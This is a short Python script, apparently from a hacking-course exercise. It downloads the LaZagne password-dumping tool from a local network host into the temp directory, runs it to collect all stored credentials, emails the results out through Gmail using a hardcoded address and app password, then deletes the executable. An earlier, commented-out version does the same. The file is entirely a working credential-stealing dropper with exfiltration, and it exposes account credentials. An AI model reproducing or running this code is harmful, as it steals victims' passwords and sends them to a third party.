#!usr/bin/env python
# CURRENT CODE DOESNOT WORK BECAUSE WIN MACHINE MAY NOT HAVE REQUEST LIB INSTALLED
# import requests, subprocess, smtplib
#
# def download(url):
#     get_response = requests.get(url)
#     file_name = url.split("/")[-1]
#
#     with open(file_name, "wb") as out_file:
#         out_file.write(get_response.content)
#
# def send_mail(email, password, message):
#     server = smtplib.SMTP("smtp.gmail.com", 587)
#     server.starttls()
#     server.login(email, password)s
#     server.sendmail(email, email, message)
#     server.quit()
#
#
# download("http://192.168.79.128/Files/LaZagne.exe")
# result = subprocess.check_output("LaZagne.exe all", shell=True).decode("utf-8", errors="ignore")
# send_mail("labX1997@gmail.com", "iiluyvjroszfjxbu", result)
# os.remove("LaZagne.exe")

# MY APPROACH:
import subprocess, sys, os,tempfile

# Install requests if not available
try:
    import requests
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "requests"])
    import requests

import subprocess, smtplib

def download(url):
    get_response = requests.get(url)
    file_name = url.split("/")[-1]

    with open(file_name, "wb") as out_file:
        out_file.write(get_response.content)

def send_mail(email, password, message):
    server = smtplib.SMTP("smtp.gmail.com", 587)
    server.starttls()
    server.login(email, password)
    server.sendmail(email, email, message)
    server.quit()

temp_directory = tempfile.gettempdir()
os.chdir(temp_directory)
download("http://192.168.79.128/Files/LaZagne.exe")
result = subprocess.check_output("LaZagne.exe all", shell=True).decode("utf-8", errors="ignore")
send_mail("labX1997@gmail.com", "iiluyvjroszfjxbu", result)
os.remove("LaZagne.exe")
